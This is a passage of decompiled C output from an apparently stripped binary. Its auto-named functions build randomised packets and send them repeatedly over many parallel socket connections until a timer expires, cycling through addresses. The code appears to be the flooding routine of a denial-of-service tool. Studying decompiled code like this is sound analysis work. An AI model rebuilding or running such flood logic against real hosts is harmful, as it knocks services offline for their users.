          FUN_00048c60(iVar18,1,7,local_c160,4);
          if (*(int *)(param_1 + 0x13cc) != 0) {
            local_4140 = 1;
            local_413c = 0;
            FUN_00048c60(iVar18,1,0xd,&local_4140,8);
          }
          iVar6 = FUN_000464d0(iVar18,&local_c150,0x10);
          if ((-1 < iVar6) || (piVar20 = (int *)FUN_00043ca4(), *piVar20 == 0x73)) {
            local_413c = 4;
            local_4140 = iVar18;
            iVar6 = FUN_000490fc(&local_4140,1,DAT_00018950,auStack_4040);
            local_c158[0] = 4;
            FUN_00046964(iVar18,1,4,local_c15c,local_c158);
            if ((0 < iVar6) &&
               (iVar6 = FUN_0003010c(iVar18,iVar26,*(undefined4 *)(param_1 + 0x13ac)), iVar6 != 0))
            {
              *(int *)(iVar2 + iVar17 * 4) = iVar18;
              *(int *)(iVar3 + iVar17 * 4) = iVar6;
              iVar17 = iVar17 + 1;
              goto LAB_00018008;
            }
          }
          FUN_0004d814(iVar18);
        }
LAB_00018008:
        if (iVar17 != 0) goto LAB_00017c8c;
LAB_00018010:
        local_4140 = 0;
        local_413c = 0;
        local_4134 = 0;
        local_4138 = DAT_0001894c;
        FUN_0004d7c0(&local_4140,0,DAT_0001894c,auStack_4040);
      }
      else {
LAB_00017c8c:
        iVar18 = 0;
        bVar1 = false;
        do {
          uVar14 = *(uint *)(iVar2 + iVar18 * 4);
          local_c158[1] = 5;
          local_c158[0] = uVar14;
          iVar4 = FUN_000490fc(local_c158,1,0);
          iVar6 = iVar18 * 4;
          if (iVar4 < 1) {
            iVar18 = iVar18 + 1;
          }
          else {
            uVar16 = local_c158[1] >> 0x10;
            if ((local_c158[1] & 0x380000) == 0) {
              if ((local_c158[1] & 0x40000) == 0) {
joined_r0x00017ca4:
                iVar4 = iVar18 + 1;
                if ((local_c158[1] & 0x10000) != 0) {
                  iVar4 = iVar18 + 1;
                  uVar11 = *(undefined4 *)(iVar3 + iVar6);
                  iVar18 = 0x20;
                  do {
                    iVar6 = FUN_000301dc(uVar11,&local_4140,0x4100);
                    if (iVar6 < 1) break;
                    iVar18 = iVar18 + -1;
                  } while (iVar18 != 0);
                }
              }
              else {
                uVar11 = *(undefined4 *)(iVar3 + iVar6);
                uVar5 = FUN_000301a8(uVar11,&local_8140,uVar7);
                uVar12 = uVar5 + 2;
                if (uVar12 != 0) {
                  uVar12 = 1;
                }
                if ((uVar12 & uVar5 >> 0x1f) == 0) goto joined_r0x00017ca4;
                FUN_000301fc(uVar11);
                FUN_0004d814(uVar14);
                iVar17 = iVar17 + -1;
                *(undefined4 *)(iVar3 + iVar6) = *(undefined4 *)(iVar3 + iVar17 * 4);
                *(uint *)(iVar3 + iVar17 * 4) = uVar16 & 0x38;
                *(undefined4 *)(iVar2 + iVar6) = *(undefined4 *)(iVar2 + iVar17 * 4);
                *(undefined4 *)(iVar2 + iVar17 * 4) = 0xffffffff;
                iVar4 = iVar18;
              }
              bVar1 = true;
              iVar18 = iVar4;
            }
            else {
              iVar17 = iVar17 + -1;
              FUN_000301fc(*(undefined4 *)(iVar3 + iVar6));
              FUN_0004d814(uVar14);
              *(undefined4 *)(iVar3 + iVar6) = *(undefined4 *)(iVar3 + iVar17 * 4);
              *(undefined4 *)(iVar3 + iVar17 * 4) = 0;
              *(undefined4 *)(iVar2 + iVar6) = *(undefined4 *)(iVar2 + iVar17 * 4);
              *(undefined4 *)(iVar2 + iVar17 * 4) = 0xffffffff;
            }
          }
        } while (iVar18 < iVar17);
        if (!bVar1) goto LAB_00018010;
      }
    } while (*(char *)(param_1 + 0x14) != '\0');
    if (iVar17 != 0) {
      iVar26 = 0;
      piVar21 = (int *)(iVar3 + -4);
      piVar20 = (int *)(iVar2 + -4);
      do {
        piVar21 = piVar21 + 1;
        iVar26 = iVar26 + 1;
        if (*piVar21 != 0) {
          FUN_000301fc();
        }
        piVar20 = piVar20 + 1;
        if (0 < *piVar20) {
          FUN_0004d814();
        }
      } while (iVar26 != iVar17);
    }
  }
LAB_00017de8:
  thunk_FUN_00044ac8(iVar2);
  thunk_FUN_00044ac8(iVar3);
  return 0;
}

// ---------------------------------------------------------
// Function: FUN_00018954 @ 00018954
// ---------------------------------------------------------

int FUN_00018954(undefined1 *param_1,int param_2,char *param_3,undefined4 param_4)

{
  uint uVar1;
  uint uVar2;
  undefined1 uVar3;
  undefined4 uVar4;
  int iVar5;
  int iVar6;
  undefined1 *puVar7;
  int iVar8;
  int iVar9;
  undefined1 auStack_38 [20];
  
  uVar4 = param_4;
  if (param_2 == 2) {
    uVar4 = 0xffffff83;
  }
  uVar3 = (undefined1)uVar4;
  if (param_2 != 2) {
    if (param_2 == 4) {
      *param_1 = 2;
      param_1[1] = 4;
      iVar9 = 8;
      FUN_0004a5cc(param_1 + 2,DAT_00018fc4 + 0x18eb8,4);
      iVar8 = 7;
      iVar6 = 6;
      goto LAB_00018998;
    }
    uVar3 = 0x82;
  }
  iVar9 = 3;
  iVar8 = 2;
  iVar6 = 1;
  *param_1 = uVar3;
LAB_00018998:
  uVar1 = FUN_0004b000(param_4);
  iVar5 = uVar1 + iVar9;
  if (0x400 < iVar5) {
    return -1;
  }
  param_1[iVar6] = 0x41;
  if (0x7e < uVar1) {
    return -1;
  }
  param_1[iVar8] = (char)uVar1;
  FUN_0004a5cc(param_1 + iVar9,param_4,uVar1);
  param_1[iVar5] = 0x87;
  if ((*param_3 == '/') && (param_3[1] == '\0')) {
    iVar6 = iVar5 + 2;
    param_1[iVar5 + 1] = 0x84;
  }
  else {
    uVar1 = FUN_0004b000(param_3);
    iVar6 = uVar1 + iVar5 + 3;
    if (0x400 < iVar6) {
      return -1;
    }
    param_1[iVar5 + 1] = 0x44;
    if (0x7e < uVar1) {
      return -1;
    }
    param_1[iVar5 + 2] = (char)uVar1;
    FUN_0004a5cc(param_1 + iVar5 + 3,param_3);
  }
  iVar8 = FUN_00048e30();
  uVar4 = *(undefined4 *)
           (DAT_00018f70 + 0x18a3c +
           (iVar8 + ((int)((ulonglong)((longlong)iVar8 * (longlong)DAT_00018f6c) >> 0x20) -
                    (iVar8 >> 0x1f)) * -3) * 4);
  iVar9 = FUN_0004b000(uVar4,(int)((longlong)iVar8 * (longlong)DAT_00018f6c));
  iVar8 = DAT_00018f74;
  iVar5 = iVar9 + iVar6 + 0xc;
  if (iVar5 < 0x401) {
    puVar7 = param_1 + iVar6;
    *puVar7 = 0;
    puVar7[1] = 9;
    FUN_0004a5cc(param_1 + iVar6 + 2,iVar8 + 0x18a8c);
    puVar7[0xb] = (char)iVar9;
    FUN_0004a5cc(param_1 + iVar6 + 0xc,uVar4,iVar9);
    iVar6 = DAT_00018f78;
    if ((-1 < iVar5) && (iVar5 + 0x15 < 0x401)) {
      puVar7 = param_1 + iVar5;
      *puVar7 = 0;
      puVar7[1] = 0x10;
      FUN_0004a5cc(param_1 + iVar5 + 2,iVar6 + 0x18ae0);
      iVar6 = DAT_00018f7c + 0x18afc;
      puVar7[0x12] = 2;
      FUN_0004a5cc(param_1 + iVar5 + 0x13,iVar6);
      uVar2 = FUN_00048e30();
      uVar1 = uVar2 & 3;
      if ((int)uVar2 < 1) {
        uVar1 = -(-uVar2 & 3);
      }
      uVar4 = *(undefined4 *)(DAT_00018f80 + 0x18b28 + uVar1 * 4);
      iVar8 = FUN_0004b000(uVar4);
      iVar6 = DAT_00018f84;
      iVar9 = iVar8 + iVar5 + 0x2a;
      if (iVar9 < 0x401) {
        param_1[iVar5 + 0x15] = 0;
        puVar7[0x16] = 0x12;
        FUN_0004a5cc(param_1 + iVar5 + 0x17,iVar6 + 0x18b60);
        puVar7[0x29] = (char)iVar8;
        FUN_0004a5cc(param_1 + iVar5 + 0x2a,uVar4,iVar8);
        iVar6 = DAT_00018f88;
        if ((-1 < iVar9) && (iVar9 + 0x1d < 0x401)) {
          puVar7 = param_1 + iVar9;
          *puVar7 = 0;
          puVar7[1] = 0x19;
          FUN_0004a5cc(param_1 + iVar9 + 2,iVar6 + 0x18bb0);
          puVar7[0x1b] = 1;
          param_1[iVar9 + 0x1c] = 0x31;
          iVar6 = FUN_00048e30();
          uVar4 = *(undefined4 *)
                   (DAT_00018f90 + 0x18bf8 +
                   (iVar6 + ((int)((longlong)iVar6 * (longlong)DAT_00018f8c >> 0x21) -
                            (iVar6 >> 0x1f)) * -9) * 4);
          iVar6 = FUN_0004b000(uVar4);
          iVar8 = iVar6 + iVar9 + 0x1f;
          if (iVar8 < 0x401) {
            param_1[iVar9 + 0x1d] = 0x7a;
            puVar7[0x1e] = (char)iVar6;
            FUN_0004a5cc(param_1 + iVar9 + 0x1f,uVar4);
            if (-1 < iVar8) {
              uVar2 = FUN_00048e30();
              uVar1 = uVar2 & 3;
              if ((int)uVar2 < 1) {
                uVar1 = -(-uVar2 & 3);
              }
              uVar4 = *(undefined4 *)(DAT_00018f94 + 0x18c58 + uVar1 * 4);
              iVar9 = FUN_0004b000(uVar4);
              iVar6 = DAT_00018f98;
              iVar5 = iVar9 + iVar8 + 9;
              if (iVar5 < 0x401) {
                puVar7 = param_1 + iVar8;
                *puVar7 = 0;
                puVar7[1] = 6;
                FUN_0004a5cc(param_1 + iVar8 + 2,iVar6 + 0x18c90);
                puVar7[8] = (char)iVar9;
                FUN_0004a5cc(param_1 + iVar8 + 9,uVar4,iVar9);
                iVar6 = DAT_00018f9c;
                if ((-1 < iVar5) && (iVar5 + 0x15 < 0x401)) {
                  puVar7 = param_1 + iVar5;
                  *puVar7 = 0;
                  puVar7[1] = 0xe;
                  FUN_0004a5cc(param_1 + iVar5 + 2,iVar6 + 0x18ce4,0xe);
                  iVar6 = DAT_00018fa0 + 0x18d08;
                  puVar7[0x10] = 4;
                  FUN_0004a5cc(param_1 + iVar5 + 0x11,iVar6);
                  iVar6 = DAT_00018fa4;
                  if (iVar5 + 0x2e < 0x401) {
                    param_1[iVar5 + 0x15] = 0;
                    puVar7[0x16] = 0xe;
                    FUN_0004a5cc(param_1 + iVar5 + 0x17,iVar6 + 0x18d2c,0xe);
                    iVar6 = DAT_00018fa8 + 0x18d50;
                    puVar7[0x25] = 8;
                    FUN_0004a5cc(param_1 + iVar5 + 0x26,iVar6,8);
                    iVar6 = DAT_00018fac;
                    if (iVar5 + 0x41 < 0x401) {
                      param_1[iVar5 + 0x2e] = 0;
                      puVar7[0x2f] = 0xe;
                      FUN_0004a5cc(param_1 + iVar5 + 0x30,iVar6 + 0x18d7c,0xe);
                      iVar6 = DAT_00018fb0 + 0x18da0;
                      puVar7[0x3e] = 2;
                      FUN_0004a5cc(param_1 + iVar5 + 0x3f,iVar6);
                      iVar6 = DAT_00018fb4;
                      if (iVar5 + 0x5a < 0x401) {
                        param_1[iVar5 + 0x41] = 0;
                        puVar7[0x42] = 0xe;
                        FUN_0004a5cc(param_1 + iVar5 + 0x43,iVar6 + 0x18dc8,0xe);
                        iVar6 = DAT_00018fb8;
                        puVar7[0x51] = 8;
                        FUN_0004a5cc(param_1 + iVar5 + 0x52,iVar6 + 0x18df0,8);
                        iVar6 = DAT_00018fbc;
                        if (iVar5 + 0x6d < 0x401) {
                          param_1[iVar5 + 0x5a] = 0x50;
                          puVar7[0x5b] = 0x11;
                          FUN_0004a5cc(param_1 + iVar5 + 0x5c,iVar6 + 0x18e18);
                          iVar6 = FUN_00048e30();
                          uVar4 = *(undefined4 *)
                                   (DAT_00018fc0 + 0x18e48 +
                                   (iVar6 + ((int)((ulonglong)
                                                   ((longlong)iVar6 * (longlong)DAT_00018f6c) >>
                                                  0x20) - (iVar6 >> 0x1f)) * -3) * 4);
                          iVar6 = FUN_0004b000(uVar4,uVar4,
                                               (int)((longlong)iVar6 * (longlong)DAT_00018f6c));
                          iVar8 = iVar6 + iVar5 + 0x6f;
                          if (iVar8 < 0x401) {
                            param_1[iVar5 + 0x6d] = 0x51;
                            puVar7[0x6e] = (char)iVar6;
                            FUN_0004a5cc(param_1 + iVar5 + 0x6f,uVar4);
                            if (-1 < iVar8) {
                              if (param_2 != 2) {
                                return iVar8;
                              }
                              FUN_0004a214(auStack_38,0x10,DAT_00018fc8 + 0x18f0c,0x200);
                              iVar6 = DAT_00018fcc;
                              if (iVar8 + 0x14 < 0x401) {
                                puVar7 = param_1 + iVar8;
                                *puVar7 = 0;
                                puVar7[1] = 0xe;
                                FUN_0004a5cc(param_1 + iVar8 + 2,iVar6 + 0x18f44,0xe);
                                puVar7[0x10] = 3;
                                FUN_0004a5cc(param_1 + iVar8 + 0x11,auStack_38);
                                return iVar8 + 0x14;
                              }
                            }
                          }
                        }
                      }
                    }
                  }
                }
              }
            }
          }
        }
      }
    }
  }
  return -1;
}

// ---------------------------------------------------------
// Function: FUN_00018fd0 @ 00018fd0
// ---------------------------------------------------------

/* WARNING: Restarted to delay deadcode elimination for space: stack */

undefined4 FUN_00018fd0(int param_1)

{
  byte bVar1;
  bool bVar2;
  undefined4 uVar3;
  undefined4 uVar4;
  int iVar5;
  int iVar6;
  int iVar7;
  int iVar8;
  uint uVar9;
  int iVar10;
  int *piVar11;
  uint uVar12;
  int extraout_r1;
  int extraout_r1_00;
  int extraout_r1_01;
  int extraout_r1_02;
  int extraout_r1_03;
  int extraout_r1_04;
  int extraout_r1_05;
  byte bVar13;
  int iVar14;
  int iVar15;
  int iVar16;
  uint uVar17;
  int iVar18;
  int iVar19;
  int iVar20;
  byte bVar21;
  uint uVar22;
  int iVar23;
  int *piVar24;
  uint uVar25;
  int iVar26;
  int iVar27;
  int iVar28;
  undefined1 *puVar29;
  int iVar30;
  int iVar31;
  uint uVar32;
  uint uVar33;
  longlong lVar34;
  undefined8 uVar35;
  undefined8 uVar36;
  undefined4 *local_1780;
  int local_177c;
  int *local_1778;
  int local_1774;
  int *local_1770;
  int local_175c;
  int local_1754;
  int local_1740;
  int local_173c;
  int local_1720;
  int local_171c;
  uint local_1718 [2];
  undefined4 local_1710;
  undefined4 local_170c;
  undefined4 local_1708;
  undefined4 local_1704;
  int local_1700;
  undefined4 local_16fc;
  undefined4 uStack_16f8;
  undefined4 uStack_16f4;
  undefined4 local_16f0;
  undefined4 uStack_16ec;
  undefined4 uStack_16e8;
  undefined4 uStack_16e4;
  undefined4 local_16e0;
  undefined4 uStack_16dc;
  undefined1 auStack_16d8 [9];
  undefined1 auStack_16cf [24];
  undefined1 auStack_16b7 [9];
  undefined2 local_16ae;
  undefined2 local_16ac;
  undefined1 uStack_1651;
  undefined1 local_1650 [512];
  undefined1 auStack_1450 [1024];
  undefined8 local_1050;
  undefined4 local_1048;
  undefined4 local_1044;
  
  local_1704 = 0;
  local_1708 = 0;
  local_170c = *(undefined4 *)(param_1 + 4);
  local_1710 = CONCAT22(*(undefined2 *)(param_1 + 2),2);
  if (*(char *)(param_1 + 0x11ac) == '\0') {
    iVar15 = FUN_00046a84();
  }
  else {
    iVar15 = param_1 + 0x11ac;
  }
  if (*(char *)(param_1 + 0x12ac) == '\0') {
    iVar16 = DAT_00019604 + 0x197c4;
  }
  else {
    iVar16 = param_1 + 0x12ac;
  }
  local_1774 = *(int *)(param_1 + 0x13b4);
  if (local_1774 < 1) {
    local_1774 = 0x40;
  }
  else if (0x3fff < local_1774) {
    local_1774 = 0x4000;
  }
  lVar34 = FUN_0004d7e4(0);
  uVar25 = *(uint *)(param_1 + 0x10);
  bVar21 = *(byte *)(param_1 + 0x22);
  if (uVar25 == 0) {
    uVar25 = 0x1e;
  }
  if (bVar21 == 0) {
    bVar21 = 1;
  }
  uVar3 = FUN_00042690(bVar21);
  uVar4 = FUN_00048e30();
  FUN_00042624(uVar4,uVar3);
  iVar6 = extraout_r1;
  bVar13 = 1;
  while ((bVar1 = bVar13 << 1, 0 < iVar6 || ((bVar21 & bVar13) == 0))) {
    bVar13 = bVar1;
    if ((bVar1 & bVar21) != 0) {
      iVar6 = iVar6 + -1;
    }
  }
  uVar33 = *(uint *)(param_1 + 0x1100);
  uVar32 = *(uint *)(param_1 + 0x1104);
  iVar5 = FUN_00018954(auStack_1450,bVar13,iVar16,iVar15);
  iVar6 = DAT_00019614;
  if (iVar5 < 1) {
    return 0;
  }
  if (bVar13 == 2) {
    iVar14 = iVar5 + 0x212;
    local_173c = DAT_00019608;
    iVar7 = iVar5 + 9;
  }
  else {
    iVar14 = iVar5 + 9;
    iVar7 = 0;
    local_173c = 0;
  }
  uVar17 = iVar14 * 200;
  iVar30 = 200;
  do {
    if (uVar17 < 0x20001) {
      iVar8 = iVar30 * iVar14;
      break;
    }
    iVar30 = iVar30 + -1;
    uVar17 = uVar17 - iVar14;
    iVar8 = iVar14;
  } while (iVar30 != 1);
  if (bVar13 == 2) {
    puVar29 = &uStack_1651;
    iVar18 = DAT_00019610 + 0x19c98;
    do {
      iVar10 = FUN_00048e30();
      puVar29 = puVar29 + 1;
      *puVar29 = *(undefined1 *)
                  (iVar18 + iVar10 + ((int)((longlong)iVar6 * (longlong)iVar10 >> 0x25) -
                                     (iVar10 >> 0x1f)) * -0x45);
    } while (local_1650 + 0x1ff != puVar29);
  }
  local_16f0 = *(undefined4 *)(DAT_000195f0 + 0x191a8);
  uStack_16ec = *(undefined4 *)(DAT_000195f0 + 0x191ac);
  uStack_16e8 = *(undefined4 *)(DAT_000195f0 + 0x191b0);
  uStack_16e4 = *(undefined4 *)(DAT_000195f0 + 0x191b4);
  local_16e0 = *(undefined4 *)(DAT_000195f0 + 0x191b8);
  uStack_16dc = *(undefined4 *)(DAT_000195f0 + 0x191bc);
  FUN_00030164(auStack_16d8,0x18,4,0,0);
  FUN_0004a5cc(auStack_16cf,DAT_000195f4 + 0x191f0,0x18);
  FUN_00030164(auStack_16b7,4,8,0,0);
  local_16ae = 0xef00;
  local_16ac = 0x100;
  iVar6 = thunk_FUN_000459e4(0x20000);
  if (iVar6 == 0) {
    return 0;
  }
  uVar17 = (uint)(lVar34 + (ulonglong)uVar25);
  iVar18 = (int)(lVar34 + (ulonglong)uVar25 >> 0x20);
  uVar32 = uVar32 & ~((int)uVar32 >> 0x1f);
  uVar25 = uVar33 & ~((int)uVar33 >> 0x1f);
  if (*(int *)(param_1 + 0x13b0) != 0) {
    local_1740 = *(int *)(param_1 + 0x13b4);
    if (local_1740 < 1) {
      local_1740 = 0x40;
    }
    else if (0x3fff < local_1740) {
      local_1740 = 0x4000;
    }
    iVar5 = FUN_000440f4(local_1740,4);
    iVar14 = FUN_000440f4(local_1740,4);
    iVar7 = FUN_000440f4(local_1740,4);
    if ((iVar7 != 0 && (iVar14 != 0 && iVar5 != 0)) &&
       (FUN_0004acb0(iVar5,0xff,local_1740 << 2), uVar36 = DAT_000195e8,
       *(char *)(param_1 + 0x14) != '\0')) {
      local_177c = 0;
      do {
        uVar35 = FUN_0004d7e4(0);
        iVar30 = (int)((ulonglong)uVar35 >> 0x20);
        uVar9 = (uint)uVar35;
        if ((int)(iVar30 - (iVar18 + (uint)(uVar9 < uVar17))) < 0 ==
            (SBORROW4(iVar30,iVar18) != SBORROW4(iVar30 - iVar18,(uint)(uVar9 < uVar17)))) break;
        if (0 < (int)uVar33) {
          uVar12 = uVar25;
          if ((int)uVar25 < (int)uVar32) {
            uVar3 = FUN_00048e30(uVar9);
            FUN_00042624(uVar3,(uVar32 + 1) - uVar25);
            uVar12 = extraout_r1_00 + uVar25;
          }
          FUN_0004db14(uVar12);
        }
        if (local_177c < local_1740) {
          iVar30 = local_177c + 4;
          local_1780 = (undefined4 *)(iVar7 + local_177c * 4);
          local_1778 = (int *)(iVar5 + local_177c * 4);
          local_1770 = (int *)(iVar14 + local_177c * 4);
          while (iVar8 = FUN_00048d70(2,1,0), -1 < iVar8) {
            uVar9 = FUN_00043d08(iVar8,3,0);
            FUN_00043d08(iVar8,4,uVar9 | 0x800);
            local_1720 = 0x40000;
            FUN_00048c60(iVar8,1,7,&local_1720,4);
            if (*(int *)(param_1 + 0x13cc) != 0) {
              local_1050 = uVar36;
              FUN_00048c60(iVar8,1,0xd,&local_1050,8);
            }
            iVar10 = FUN_000464d0(iVar8,&local_1710,0x10);
            if ((iVar10 < 0) && (piVar11 = (int *)FUN_00043ca4(), *piVar11 != 0x73)) {
LAB_00019908:
              FUN_0004d814(iVar8);
              break;
            }
            local_16fc = 4;
            local_1700 = iVar8;
            iVar10 = FUN_000490fc(&local_1700,1,DAT_000195f8);
            local_1718[0] = 4;
            local_171c = 0;
            FUN_00046964(iVar8,1,4,&local_171c,local_1718);
            if ((iVar10 < 1) ||
               ((local_171c != 0 ||
                (iVar10 = FUN_0003010c(iVar8,iVar15,*(undefined4 *)(param_1 + 0x13ac)), iVar10 == 0)
                ))) goto LAB_00019908;
            iVar23 = 0x32;
            iVar31 = -9;
            while (*(char *)(param_1 + 0x14) != '\0') {
              iVar31 = FUN_000301a8(iVar10,&local_16f0,0x46);
              if (iVar31 != -2) goto LAB_00019524;
              local_1050 = 0;
              local_1044 = 0;
              local_1048 = DAT_000195fc;
              FUN_0004d7c0(&local_1050,0);
              iVar23 = iVar23 + -1;
              iVar31 = -2;
              if (iVar23 == 0) goto LAB_00019900;
            }
            if (iVar31 == -2) {
LAB_00019900:
              FUN_000301fc(iVar10);
              goto LAB_00019908;
            }
LAB_00019524:
            *local_1778 = iVar8;
            *local_1770 = iVar10;
            local_177c = local_177c + 1;
            *local_1780 = 1;
            local_175c = local_177c;
            if ((local_1740 <= local_177c) ||
               (local_1780 = local_1780 + 1, local_1778 = local_1778 + 1,
               local_1770 = local_1770 + 1, local_175c = iVar30, iVar30 == local_177c))
            goto LAB_00019574;
          }
          if (local_177c == 0) goto LAB_00019920;
          local_175c = local_177c;
        }
        else {
          local_175c = local_177c;
        }
LAB_00019574:
        local_1780 = (undefined4 *)0x0;
        bVar2 = false;
        local_177c = local_175c;
        do {
          iVar8 = *(int *)(iVar5 + (int)local_1780 * 4);
          iVar30 = (int)local_1780 * 4;
          if (iVar8 < 1) {
            local_1780 = (undefined4 *)((int)local_1780 + 1);
          }
          else {
            iVar10 = FUN_00018954(auStack_1450,bVar13,iVar16,iVar15);
            if (iVar10 < 1) {
              FUN_000301fc(*(undefined4 *)(iVar14 + iVar30));
              FUN_0004d814(iVar8);
              iVar8 = local_177c + 0x3fffffff;
              local_177c = local_177c + -1;
              *(undefined4 *)(iVar14 + iVar30) = *(undefined4 *)(iVar14 + iVar8 * 4);
              *(undefined4 *)(iVar5 + iVar30) = *(undefined4 *)(iVar5 + iVar8 * 4);
              *(undefined4 *)(iVar7 + iVar30) = *(undefined4 *)(iVar7 + iVar8 * 4);
              *(undefined4 *)(iVar14 + iVar8 * 4) = 0;
              *(undefined4 *)(iVar5 + iVar8 * 4) = 0xffffffff;
            }
            else {
              iVar23 = local_173c + iVar10 + 9;
              iVar31 = iVar23 * 500;
              local_1754 = 500;
              do {
                if (iVar31 <= DAT_00019600) {
                  local_1754 = local_1754 << 1;
                  goto LAB_00019640;
                }
                local_1754 = local_1754 + -1;
                iVar31 = iVar31 - iVar23;
              } while (local_1754 != 1);
              local_1754 = 2;
              iVar31 = iVar23;
LAB_00019640:
              iVar19 = *(int *)(iVar7 + iVar30);
              if (bVar13 == 2) {
                iVar28 = iVar6 + iVar10 + 9;
                iVar26 = iVar19;
                iVar27 = iVar6;
                do {
                  FUN_00030164(iVar27,iVar10,1,4,iVar26);
                  FUN_0004a5cc(iVar27 + 9,auStack_1450,iVar10);
                  FUN_00030164(iVar28,0x200,0,1,iVar26);
                  iVar26 = iVar26 + 2;
                  FUN_0004a5cc(iVar28 + 9,local_1650,0x200);
                  iVar27 = iVar27 + iVar23;
                  iVar28 = iVar28 + iVar23;
                } while (iVar26 != local_1754 + iVar19);
              }
              else {
                iVar26 = iVar6;
                iVar27 = iVar19;
                do {
                  FUN_00030164(iVar26,iVar10,1,5,iVar27);
                  iVar27 = iVar27 + 2;
                  FUN_0004a5cc(iVar26 + 9,auStack_1450,iVar10);
                  iVar26 = iVar26 + iVar23;
                } while (local_1754 + iVar19 != iVar27);
              }
              *(int *)(iVar7 + iVar30) = local_1754 + iVar19;
              uVar3 = *(undefined4 *)(iVar14 + iVar30);
              iVar10 = FUN_000301a8(uVar3,iVar6,iVar31);
              if (iVar10 == -2) {
                local_1780 = (undefined4 *)((int)local_1780 + 1);
                bVar2 = true;
              }
              else if (iVar10 < 0) {
                FUN_000301fc(uVar3);
                FUN_0004d814(iVar8);
                iVar8 = local_177c + 0x3fffffff;
                local_177c = local_177c + -1;
                *(undefined4 *)(iVar14 + iVar30) = *(undefined4 *)(iVar14 + iVar8 * 4);
                *(undefined4 *)(iVar5 + iVar30) = *(undefined4 *)(iVar5 + iVar8 * 4);
                *(undefined4 *)(iVar7 + iVar30) = *(undefined4 *)(iVar7 + iVar8 * 4);
                *(undefined4 *)(iVar14 + iVar8 * 4) = 0;
                *(undefined4 *)(iVar5 + iVar8 * 4) = 0xffffffff;
              }
              else {
                local_1780 = (undefined4 *)((int)local_1780 + 1);
                FUN_000301dc(uVar3,&local_1050,0x1000);
                bVar2 = true;
              }
            }
          }
        } while ((int)local_1780 < local_177c);
        if (!bVar2) {
LAB_00019920:
          local_1048 = DAT_0001960c;
          local_1050 = 0;
          local_1044 = 0;
          FUN_0004d7c0(&local_1050);
        }
      } while (*(char *)(param_1 + 0x14) != '\0');
      if (local_177c != 0) {
        iVar15 = 0;
        piVar24 = (int *)(iVar14 + -4);
        piVar11 = (int *)(iVar5 + -4);
        do {
          piVar24 = piVar24 + 1;
          iVar15 = iVar15 + 1;
          if (*piVar24 != 0) {
            FUN_000301fc();
          }
          piVar11 = piVar11 + 1;
          if (0 < *piVar11) {
            FUN_0004d814();
          }
        } while (iVar15 != local_177c);
      }
    }
    thunk_FUN_00044ac8(iVar5);
    thunk_FUN_00044ac8(iVar14);
    thunk_FUN_00044ac8(iVar7);
    thunk_FUN_00044ac8(iVar6);
    return 0;
  }
  if (bVar13 == 2) {
    iVar10 = iVar6 + iVar5 + 9;
    iVar15 = 0;
    iVar16 = iVar6;
    do {
      FUN_00030164(iVar16,iVar5,1,4,1);
      FUN_0004a5cc(iVar16 + 9,auStack_1450,iVar5);
      FUN_00030164(iVar10,0x200,0,1,1);
      FUN_0004a5cc(iVar10 + 9,local_1650,0x200);
      iVar15 = iVar15 + 1;
      iVar16 = iVar16 + iVar14;
      iVar10 = iVar10 + iVar14;
    } while (iVar30 != iVar15);
  }
  else {
    iVar15 = 0;
    iVar16 = iVar6;
    do {
      FUN_00030164(iVar16,iVar5,1,5,1);
      iVar15 = iVar15 + 1;
      FUN_0004a5cc(iVar16 + 9,auStack_1450,iVar5);
      iVar16 = iVar16 + iVar14;
    } while (iVar30 != iVar15);
  }
  iVar15 = FUN_000440f4(0x4000,4);
  if (iVar15 == 0) goto LAB_00019c60;
  iVar16 = FUN_000440f4(0x4000,4);
  if (*(char *)(param_1 + 0x28) == '\x1f') {
    local_1718[0] = FUN_00048104(*(undefined4 *)(param_1 + 0x24));
    local_1718[0] = local_1718[0] & 0xfffffffe;
    local_1718[1] = FUN_00048104(*(undefined4 *)(param_1 + 0x24));
    local_1718[1] = local_1718[1] | 1;
    local_1700 = local_1710;
    local_16fc = local_170c;
    uStack_16f8 = local_1708;
    uStack_16f4 = local_1704;
    if (*(char *)(param_1 + 0x14) == '\0') goto LAB_0001a5cc;
    iVar10 = iVar30 * 2 + 1;
    iVar5 = 0;
    do {
      uVar36 = FUN_0004d7e4(0);
      iVar31 = (int)((ulonglong)uVar36 >> 0x20);
      uVar9 = (uint)uVar36;
      if ((int)(iVar31 - (iVar18 + (uint)(uVar9 < uVar17))) < 0 ==
          (SBORROW4(iVar31,iVar18) != SBORROW4(iVar31 - iVar18,(uint)(uVar9 < uVar17)))) break;
      if (0 < (int)uVar33) {
        uVar12 = uVar25;
        if ((int)uVar25 < (int)uVar32) {
          uVar3 = FUN_00048e30(uVar9);
          FUN_00042624(uVar3,(uVar32 + 1) - uVar25);
          uVar12 = extraout_r1_05 + uVar25;
        }
        FUN_0004db14(uVar12);
      }
      if (iVar5 < local_1774) {
        uVar12 = FUN_00048e30();
        uVar9 = uVar12 & 1;
        if ((int)uVar12 < 0) {
          uVar9 = -uVar9;
        }
        local_16fc = FUN_00046a4c(local_1718[uVar9]);
        iVar31 = FUN_00017178(&local_1700,*(undefined4 *)(param_1 + 0x13cc));
        if (-1 < iVar31) {
          *(int *)(iVar16 + iVar5 * 4) = iVar10;
          *(int *)(iVar15 + iVar5 * 4) = iVar31;
          local_1050 = CONCAT44(4,iVar31);
          iVar23 = FUN_000490fc(&local_1050,1,2000);
          local_171c = 4;
          iVar5 = iVar5 + 1;
          local_1720 = 0;
          FUN_00046964(iVar31,1,4,&local_1720,&local_171c);
          if ((0 < iVar23) && (local_1720 == 0)) {
            FUN_00048c0c(iVar31,&local_16f0,0x46,DAT_00019618);
            FUN_000170d4(iVar6,iVar30,iVar14,iVar7,1);
            FUN_00048c0c(iVar31,iVar6,iVar8,DAT_00019618);
          }
          goto LAB_0001a314;
        }
        if (iVar5 != 0) goto LAB_0001a314;
      }
      else {
LAB_0001a314:
        iVar23 = 0;
        iVar31 = iVar5;
        do {
          while( true ) {
            iVar26 = *(int *)(iVar15 + iVar23 * 4);
            iVar19 = iVar23 * 4;
            iVar5 = iVar31;
            if (0 < iVar26) break;
LAB_0001a428:
            iVar23 = iVar23 + 1;
            if (iVar31 <= iVar23) goto LAB_0001a434;
          }
          iVar28 = *(int *)(iVar16 + iVar23 * 4);
          FUN_000170d4(iVar6,iVar30,iVar14,iVar7,iVar28);
          iVar27 = FUN_00048c0c(iVar26,iVar6,iVar8,DAT_00019618);
          if (iVar27 < 0) {
            piVar11 = (int *)FUN_00043ca4();
            if (*piVar11 == 0xb) goto LAB_0001a428;
          }
          if (iVar8 == iVar27) {
            *(int *)(iVar16 + iVar19) = iVar30 * 2 + iVar28;
